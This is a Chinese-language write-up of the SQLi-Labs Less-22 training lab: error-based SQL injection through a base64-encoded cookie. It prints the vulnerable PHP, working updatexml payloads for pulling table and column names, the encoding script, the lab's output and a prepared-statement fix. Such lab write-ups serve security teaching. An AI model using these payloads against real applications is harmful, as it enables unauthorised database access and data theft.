# SQLi-Labs Less-22 Cookie Base64 双引号注入 通关笔记

> L22 = L21 换成了双引号，且**没有括号**。
>
> 就这两点差别。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-22 (Cookie Injection - Base64 encoded - Double quotes) |
| 地址 | `http://localhost/sqli-labs/Less-22/` |
| 注入点 | Cookie `uname`（base64） |
| 闭合 | **`"`**（无括号） |

---

## 二、后台代码

```php
$cookee = base64_decode($cookee);
$cookee1 = '"'. $cookee. '"';                       // 加双引号
$sql = "SELECT * FROM users WHERE username=$cookee1 LIMIT 0,1";
```

**等价于：**

```sql
SELECT * FROM users WHERE username="$cookee" LIMIT 0,1
```

**闭合符 = `"`**

---

## 三、我的解题步骤

### 步骤 1：构造明文 payload

```
1" and updatexml(1,concat(0x7e,database()),1) #
```

### 步骤 2：base64 编码

```python
import base64
base64.b64encode('1" and updatexml(1,concat(0x7e,database()),1) #'.encode()).decode()
```

### 步骤 3：塞进 Cookie

```
uname=<base64>
```

**实测返回：**

```
Issue with your mysql: XPATH syntax error: '~security~'
```

### 步骤 4：爆表名字段

**明文：**

```
1" and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) #
```

**编码后放 Cookie，实测：**

```
'~emails,referers,uagents,users~'
```

```
1" and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) #
```

**实测：**

```
'~id,username,password~'
```

---

## 四、L21 / L22 对比

| | L21 | **L22** |
| --- | --- | --- |
| 闭合 | `')` | **`"`** |
| 括号 | 有 | **无** |
| 引号 | 单 | **双** |
| 编码 | base64 | base64 |
| 注释 | `#` | `#` |
| 方法 | 报错注入 | 报错注入 |

### 4.1 一句话

**L21 是 `('...')`，L22 是 `"..."`。**

---

## 五、踩坑

### 坑 1：照抄 L21 的 `')`

**L22 没有括号，写 `')` 会报语法错。**

### 坑 2：用 `-- `

**Header 吃空格，用 `#`。**

### 坑 3：base64 编码错

**编码前的明文一定要对，编码后别再加空格。**

### 坑 4：忘记 URL 编码

**base64 里的 `+` 和 `/` 在 URL 里有特殊含义，要 `%2B` / `%2F`。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? LIMIT 0,1");
$stmt->bind_param('s', $cookee);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"` |
| 编码 | base64 |
| 注释 | `#` |
| 和 L21 差别 | 引号类型 + 有无括号 |

**一句话**：

> **L22 就是 L21 把 `')` 换成 `"`。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MDN: base64](https://developer.mozilla.org/zh-CN/docs/Glossary/Base64)
